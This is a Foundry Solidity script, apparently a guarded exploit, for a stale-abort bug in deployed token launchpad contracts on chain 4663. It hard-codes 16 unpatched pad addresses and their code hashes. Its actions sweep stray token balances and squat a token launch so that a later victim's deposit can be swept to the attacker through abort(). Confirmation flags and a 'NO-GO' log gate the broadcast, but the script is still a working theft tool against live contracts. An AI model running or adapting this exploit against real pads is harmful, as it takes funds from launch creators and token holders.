// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Script, console2} from "forge-std/Script.sol";

interface IERC20L {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IPadV2 {
    struct CreateParams {
        address token; string name; string symbol; uint256 supply; bytes32 vanitySalt;
        uint64 startMcapUsd8; uint64 gradMcapUsd8; uint16 startTaxBps; uint16 taxDecayPerMinuteBps;
        bool sellsEnabled; uint32 bufferSecs; uint8 unsoldMode; bool eoaOnly; bool openEnded;
        uint16 postTaxBps; uint8 bondVenue; uint32 maxBuyPpm;
    }
    function createLaunch(CreateParams calldata p) external payable returns (uint256 id, address token);
    function abort(uint256 id) external;
    function arm(uint256 id, uint256 supplyWei) external;
    function launchCount() external view returns (uint256);
    function launchFeeWei() external view returns (uint256);
    function quote() external view returns (address);
    function launchIdOfToken(address token) external view returns (uint256);
    function getLaunch(uint256 id) external view returns (
        address token, address creator, uint64 startMcapUsd8, uint64 gradMcapUsd8,
        uint16 startTaxBps, uint16 decayPerMinuteBps, uint16 creatorFeeBpsSnap, uint16 protocolFeeBpsSnap,
        uint32 windowSecs, uint64 startTime, uint64 deadline, bool externalToken, bool sellsEnabled,
        bool armed, bool graduated, bool bonded, bool aborted, uint256 loadedSupply,
        uint256 vQuote, uint256 vToken, uint256 realQuote, uint256 buyCount
    );
}

/// @notice EX-377 guarded script (NO-GO unless a victim arms an external token on an
/// unpatched pad). Bug: unpatched abort(id) has no l.aborted / launchIdOfToken==id guard
/// and sweeps the whole pad balance of l.token to the stale creator.
///
/// Default mode simulates with dummy key 1 (no transactions sent). Broadcast requires
/// CONFIRM_BROADCAST=YES, ACK_NO_GO=YES and PRIVATE_KEY.
/// ACTION=preflight (default) | sweep_stray | squat | abort
contract StonkStaleAbort is Script {
    bytes32 constant DEFAULT_PAD_HASH = 0xd668fca053f7a82cfeb38a9afd2a57829c90236ba42e470fe1be87fc66437133;

    function expectedHash(address pad) internal pure returns (bytes32 h) {
        if (pad == 0x0c3b4EDED41696eFF0ed70841f132B519d81c947) return 0x9d5be52846764d437e991d78d881c00186524c9d476b8282d77096aa31f59281;
        if (pad == 0x2e512f316751589eB521B7c55Ee9E824ABb80B8E) return 0x377605a583b4e67b5d72b9b76a499f87ed6ba513d7925ad7b6a1f8d9d5bf82ac;
        if (pad == 0x4B9Dcd6CCFAeF0f6D23065Dd78E79d5E20ec8cFD) return 0x1d7487e74ff0efbf5e51a622d34b96cbfaf45a8cdc7c25f8b7693fc8c6259afe;
        if (pad == 0x77103B69f680BCd3df75F7D7ed3a67030130736a) return 0xc882dad9fed3441fac7f87394780f86a78ffb92443b85a17039d3cdcd1dc49f4;
        if (pad == 0x8f6782c5Aa37804d08a9b7bf3984Ff3245Fd6cD4) return 0xd668fca053f7a82cfeb38a9afd2a57829c90236ba42e470fe1be87fc66437133;
        if (pad == 0xa70A17f5522Bb0c701380Df1b0897b4BE5161564) return 0x323b6db05d7337ef25ed68089657af25dcb4bb3457d7cefbeec893134b8ba935;
        if (pad == 0xABEa69101B2a19347A34339F24cAD8b9523E9c29) return 0x8e29dcdde3a878f2384cbda5c2300e77d7fea299b79def5fd1be9d5700deda53;
        if (pad == 0xB0453A81Cbf963903409FFF18AD92941e1c7a864) return 0x657f47f2a463ec6e37224eee7d7d153b6a2861bf926e2cddeba2ec23b15e709e;
        if (pad == 0xbAb114C56d12d26e901D0f14B4583Cc0a02537b4) return 0xb7c89b05f3ed00eb8afbc0b5517af285a063b961c5e257e911c2cc79b28bd65b;
        if (pad == 0xcCfe8A38D0C1ba104E362eDCf85DAda11de2Ae62) return 0xfd410efd0dfe8b27cec87dc67113ea4b254268fe34d1832f3dc92df1188d67d4;
        if (pad == 0xd31228e555d0759ed627E3249Ab6F7C286b9B8af) return 0x2b92ced0a0d35e0459689aee756925d9918fd1cebe7c2ef675261f44ff1e56ae;
        if (pad == 0xd4F20033586977A2511f4A2DB4aF7C79a340D70a) return 0xb3ad0eb6e6cb6fc11ec113a0126a8ecaf5f671f184b2445bc7c61d94026d36ab;
        if (pad == 0xDb3C81C841ff88db6cDFbDDB0eE049D162A6053B) return 0x270f9fa42df3050d59b6a4c11974f899a1c404171838499a13d07f9b1ff96881;
        if (pad == 0xEcA5726dae1e53365c37fFc02369d947A91d71f9) return 0xea44430fca3e9fe18dd54972bcf0a843e3582a6a740027b7fa49e5631809175d;
        if (pad == 0xEe96d955d5634813374ecE4C74F2C0ff71B1F9fB) return 0x742a8791f25ca25df3211e502b8fdf414d8f4ac4b53b7dcea9036216e98d1fb8;
        if (pad == 0xFCd61B25BbF3AbD6cf0070D6328E351cc30EEC9f) return 0x6d345abfc9ebfb122a37f7bdda83f21feafe575501a9ac0df56116739edf653f;
        if (pad == 0xFDEb6d19354ed2eB905bfB9899086A5270302eF3) return 0xa06b3fa89f89e03ed7ad17b5cfc081e8b2ebe2e3f7b2ee88bb8f990b7264ebd7;
        return bytes32(0);
    }

    function _params(address tok) internal pure returns (IPadV2.CreateParams memory p) {
        p.token = tok;
        p.startMcapUsd8 = 1e11;
        p.gradMcapUsd8 = 5e12;
        p.startTaxBps = 1000;
        p.taxDecayPerMinuteBps = 100;
        p.sellsEnabled = false;
    }

    receive() external payable {}

    function run() external {
        require(block.chainid == 4663, "wrong chain: Robinhood Chain (4663) required");
        address padAddr = vm.envOr("PAD", address(0x8f6782c5Aa37804d08a9b7bf3984Ff3245Fd6cD4));
        bytes32 eh = expectedHash(padAddr);
        require(eh != bytes32(0), "PAD is not one of the 16 unpatched V1/V2orig pads");
        require(padAddr.codehash == eh, "pad codehash changed");
        IPadV2 pad = IPadV2(padAddr);
        address quote = pad.quote();
        uint256 fee = pad.launchFeeWei();
        uint256 lc = pad.launchCount();
        string memory action = vm.envOr("ACTION", string("preflight"));
        address token = vm.envOr("TOKEN", address(0));
        uint256 id = vm.envOr("ID", uint256(0));

        bool confirmed = keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) == keccak256(bytes("YES"));
        uint256 pk = 1;
        if (confirmed) {
            require(keccak256(bytes(vm.envOr("ACK_NO_GO", string("")))) == keccak256(bytes("YES")), "NO-GO: set ACK_NO_GO=YES");
            pk = vm.envUint("PRIVATE_KEY");
        } else {
            vm.deal(vm.addr(pk), 1 ether);
        }
        address sender = vm.addr(pk);
        console2.log("chainid", block.chainid);
        console2.log("pad", padAddr);
        console2.log("quote", quote);
        console2.log("launchFeeWei", fee);
        console2.log("launchCount", lc);
        console2.log("sender", sender);
        console2.log("action", action);
        console2.log("confirmed broadcast", confirmed ? 1 : 0);
        console2.log("NO-GO: no live victim; standing value is permissionless strays < $0.021 gross");

        if (keccak256(bytes(action)) == keccak256(bytes("preflight"))) {
            if (token != address(0)) {
                console2.log("launchIdOfToken", pad.launchIdOfToken(token));
                console2.log("pad token balance", IERC20L(token).balanceOf(padAddr));
                console2.log("token == quote?", token == quote);
            }
            return;
        }
        require(token != address(0), "set TOKEN");
        require(token != quote, "token cannot equal quote");
        require(pad.launchIdOfToken(token) == 0, "token already in use (active launch)");

        if (keccak256(bytes(action)) == keccak256(bytes("sweep_stray"))) {
            uint256 padBal = IERC20L(token).balanceOf(padAddr);
            require(padBal > 0, "no stray balance to sweep");
            uint256 before = IERC20L(token).balanceOf(sender);
            vm.startBroadcast(pk);
            (uint256 newId,) = pad.createLaunch{value: fee}(_params(token));
            pad.abort(newId);
            vm.stopBroadcast();
            uint256 got = IERC20L(token).balanceOf(sender) - before;
            console2.log("swept id", newId);
            console2.log("swept token amount", got);
        } else if (keccak256(bytes(action)) == keccak256(bytes("squat"))) {
            vm.startBroadcast(pk);
            (uint256 newId,) = pad.createLaunch{value: fee}(_params(token));
            pad.abort(newId);
            vm.stopBroadcast();
            console2.log("stale aborted launch id created", newId);
            console2.log("Now wait for a victim to createLaunch+arm the same TOKEN, then run ACTION=abort ID=newId");
        } else if (keccak256(bytes(action)) == keccak256(bytes("abort"))) {
            require(id > 0, "set ID");
            (address t, address creator, uint64 sm, uint64 gm, uint16 st, uint16 dpm, uint16 cf, uint16 pf, uint32 ws, uint64 sTime, uint64 dl, bool ext, bool sells, bool armed, bool grad, bool bonded, bool aborted, uint256 loaded, uint256 vq, uint256 vt, uint256 rq, uint256 buyCount) = pad.getLaunch(id);
            console2.log("launch token", t);
            console2.log("launch creator", creator);
            console2.log("bonded/aborted/buyCount", bonded, aborted, buyCount);
            require(creator == sender, "sender is not launch creator");
            require(!bonded && buyCount == 0, "launch not abortable");
            uint256 padBal = IERC20L(token).balanceOf(padAddr);
            console2.log("pad token balance before stale abort", padBal);
            vm.startBroadcast(pk);
            pad.abort(id);
            vm.stopBroadcast();
            console2.log("stale abort executed; whole pad balance swept to creator");
        } else {
            revert("ACTION must be preflight|sweep_stray|squat|abort");
        }
    }
}
